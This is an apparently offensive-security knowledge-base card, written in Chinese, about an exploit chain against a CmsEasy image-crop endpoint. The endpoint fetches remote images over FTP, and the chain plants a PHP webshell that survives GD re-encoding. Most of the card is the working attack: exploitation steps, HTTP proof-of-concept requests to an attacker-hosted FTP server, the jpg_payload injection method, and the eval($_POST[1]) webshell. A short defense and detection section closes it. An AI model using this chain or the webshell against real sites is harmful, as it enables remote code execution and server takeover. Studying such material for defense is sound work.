---
id: web-generic-file-upload-cutimage-gd-reencode-jpeg-payload-webshell
title: 图片裁剪接口后缀可控 + GD 重编码存活 JPEG 图片马：FTP 投递经 GD 处理仍幸存的 PHP 载荷 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: cutimage-gd-reencode-jpeg-payload-webshell
tags:
- web
- php
- file-upload
- image-shell
- gd
- jpeg
- ftp
- webshell
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V994
  verified_at: '2026-11-21T18:16:03+08:00'
  notes: 已对照原文与关键图01-04核对并修正卡片：图01/02暴露CMS为CmsEasy 5_6_0_20160825_UTF8（已补别名与原理说明）；图03的POST仅含pic=1ftp://.../1.php等参数且响应保存为/upload/images/202007/时间戳.php，证明落盘扩展名跟随pic值后缀而非独立POST字段，已修正PoC与利用步骤注释；图04蚁剑成功连接upload/images/202007下.php文件，getshell成立。jpg_payload脚本与GD重编码存活原理和原文一致。dedup_review核对成立：与web-generic-file-upload-image-render-payload-survival共享GD重编码原语但该卡依赖文件包含执行，本条为远程FTP拉图加后缀可控直接落.php，与lightcms catchImage卡相比多GD重编码存活要求，非同链，保留。原文未明确声明受影响版本（图为CmsEasy 5.6.0），未设affected_versions。图片读取4/18，其余为过程截图按预算策略性未读。
url: /docs/web/generic/file-upload/web-generic-file-upload-cutimage-gd-reencode-jpeg-payload-webshell/
draft: false
kb_aliases:
- cut_image 图片马 getshell
- GD 重编码图片马
- jpg_payload 绕过 GD
- 图片裁剪后缀可控
- FTP 远程图片 木马
- GD 处理后 payload 存活
- CmsEasy cut_image 图片马
---

## 一句话结论

CMS 前台的图片裁剪接口（`POST /index.php?case=tool&act=cut_image`）通过 `pic` 参数拉取远程图片（支持 `ftp://`）并用 PHP GD 裁剪/缩放后落盘，保存文件后缀又取自客户端 POST 数据；普通「图片尾部拼 PHP」的图片马会在 GD 重编码时被破坏，攻击者改用能存活 `imagecreatefromjpeg` + `imagecopyresized/imagecopyresampled` 的 JPEG 载荷注入脚本（jpg_payload 算法，在 SOS 扫描数据前插入 `<?php ...?>` 并以 N 个 NUL 填充、遍历 pad 直到重编码后图片仍合法且载荷保留），先把底图经接口处理一遍取回 GD 输出，再注入载荷、以 `.php` 名经 FTP 托管，最后让接口按攻击者后缀保存，即可在 Web 目录落可执行 PHP 并 getshell。

## 原理

- **接口数据流**：`case=tool&act=cut_image` 接收 `pic`、`w/h/x1/y1/x2/y2`，服务端把 `pic` 当图片地址拉取（原文实测支持 `ftp://`），用 GD 加载、按裁剪参数重采样后保存；原文指出“漏洞代码直接取 POST 数据后缀作为后缀”，即落盘扩展名由客户端控制；原文截图显示扩展名跟随 `pic` 值的后缀——`pic=1ftp://.../1.php` 时响应保存为 `/upload/images/202007/<timestamp>.php`，POST 中无其它后缀字段。原文截图同时暴露该 CMS 为 CmsEasy（Generator: CmsEasy 5_6_0_20160825_UTF8）。
- **GD 重编码会杀死普通图片马**：`imagecreatefromjpeg()` 解码 + `imagecopyresized()/imagecopyresampled()` 重新编码后，原 JPEG 的注释段、尾部附加数据都会被丢弃；直接 `copy /b normal.jpg + shell.php shell.php` 的载荷无法幸存。
- **GD 幸存注入（jpg_payload）**：Black2Fan 的 jpg_payload 算法解析 JPEG 段，在 SOS（0xDA）扫描数据之前插入 `$miniPayload . str_repeat("\0", $pad)`；通过设置错误处理器捕获 GD 的 `N extraneous bytes before marker` 报错拿到多余字节数 `$extraBytes`，再按 `$nullbytePayloadSize + $imageStreamSize - $extraBytes` 截断调整，循环 pad=0..1023，直到 `imagecreatefromjpeg` 仍能成功解析且输出图片中保留 `<?php ...?>`。
- **为什么最终可执行**：文件内容仍是合法 JPEG，服务端 GD 会正常处理并按攻击者后缀保存为 `.php`；Web 服务器按 PHP 解析时，PHP 解释器扫描文件内容遇到 `<?php eval(...);?>` 即执行，JPEG 二进制部分只作为输出前的内容。
- **FTP 的作用**：目标接口只接受 `pic` 远程地址，攻击者用自建 FTP 托管大图/载荷图；先让目标处理一次正常大图并取回结果，保证底图的编码参数与目标 GD 输出一致，注入后的图再次过 GD 才更可能保持不变。原文流程即：FTP 上传大图 → cut_image 拉取并生成 → 下载处理后图片 → jpg_payload 注入 → 改名 `.php` 上传 FTP → cut_image 以 `.php` 后缀落盘。

## 触发条件

- 存在图片裁剪/缩放/缩略图接口，接受用户提供的远程地址（尤其支持 `ftp://`/`http://`）。
- 保存文件的扩展名/后缀取自客户端参数（原文明确存在该特性）。
- 服务端启用 GD（`imagecreatefromjpeg` 等），落盘目录位于 Web 根且 PHP 可解析。
- 攻击者可自建 FTP 或 HTTP 托管图片。

## 利用步骤

1. 自建 FTP（可匿名/账号），准备一张较大且能被 GD 正常处理的 JPEG 上传。
2. 调用裁剪接口让目标拉取该图并生成处理后的图片（`pic=1ftp://<ftp>/<file>.jpg&w=..&h=..&x1=..&x2=..&y1=..&y2=..`），从响应/保存路径取回 GD 处理后的图片。
3. 在本地 PHP+GD 环境运行 jpg_payload 脚本，设置 `$miniPayload='<?php eval($_POST[1]);?>'`，对第 2 步图片注入，得到 `payload_*.jpg`。
4. 将 payload 图片改名为 `.php`（FTP 不校验扩展名）上传到 FTP。
5. 再次调用裁剪接口，`pic=1ftp://<ftp>/<payload>.php`（落盘扩展名跟随 pic 值后缀成为 `.php`）；服务端 GD 处理后将载荷写入 Web 目录。
6. 访问保存路径 / 用蚁剑连接 `$_POST[1]`，确认命令执行。

## PoC

```http
# 1) 让目标拉取 FTP 上的正常图片并做 GD 处理
POST /index.php?case=tool&act=cut_image HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

pic=1ftp://<attacker-ftp>/<normal>.jpg&w=228&h=146&x1=0&x2=228&y1=0&y2=146
```

```text
# 2) 下载目标处理后的图片，本地注入（jpg_payload 算法）：
#    $miniPayload = '<?php eval($_POST[1]);?>';
#    php jpg_payload.php <processed>.jpg   -> payload_<processed>.jpg
# 3) 改名 .php 上传回 FTP，再让目标拉取并以 .php 后缀保存：
```

```http
POST /index.php?case=tool&act=cut_image HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

pic=1ftp://<attacker-ftp>/<payload>.php&w=228&h=146&x1=0&x2=228&y1=0&y2=146
# pic 值以 .php 结尾，落盘扩展名随之成为 .php（原文响应：/upload/images/202007/<timestamp>.php）
```

```php
<?php eval($_POST[1]);?>
```

## 变体与关联

- 变体：`pic` 支持 `http://` 时用 HTTP 托管；若接口只允许图片后缀，可把载荷图命名为 `.jpg` 再依赖 pic 值后缀落 `.php`。
- 变体：其它“远程抓图 + 重编码 + 客户端决定后缀”的缩略图/水印/头像裁剪接口同理。
- 关联：[[web-generic-file-upload-image-render-payload-survival]]（同一底层原语：GD 重渲染会丢弃尾部载荷，需用 jpg_payload 等把载荷写进渲染后仍保留的 JPEG 结构；该卡最终依赖文件包含/解析入口执行，本条则靠保存后缀可控直接落 `.php` 执行，且入口是远程 FTP 拉图而非上传）、[[web-generic-file-upload-lightcms-neditor-catchimage-remote-download-extension-webshell]]（远程 URL + URL 后缀落盘）、[[web-generic-file-upload-thinkphp-get-image-no-check-uploads-php]]（客户端文件名决定扩展名）、[[web-generic-file-upload-faka-md5-path-buildsavename-php-image-shell]]（图片马 + 保存名可控）、[[web-generic-file-upload-image-zip-polyglot-symlink-read]]（图片多义文件）。

## 检测与防御

- 远程抓图只允许白名单协议（https/内部图片服务）与域名，禁止 `ftp://`、`file://`、内网地址。
- 保存文件后缀由服务端白名单决定（jpg/png/webp），不使用客户端参数；落盘目录禁止 PHP 解析。
- 图片必须经服务端重新编码为干净图片（解码后重建，不带原始扫描数据），并校验 `getimagesize`/图像解码成功。
- 检测：`pic` 参数出现 `ftp://`/`file://`/内网 IP；图片裁剪接口请求后出现 `.php` 文件；上传目录新增图片头文件且被 Web 访问执行。
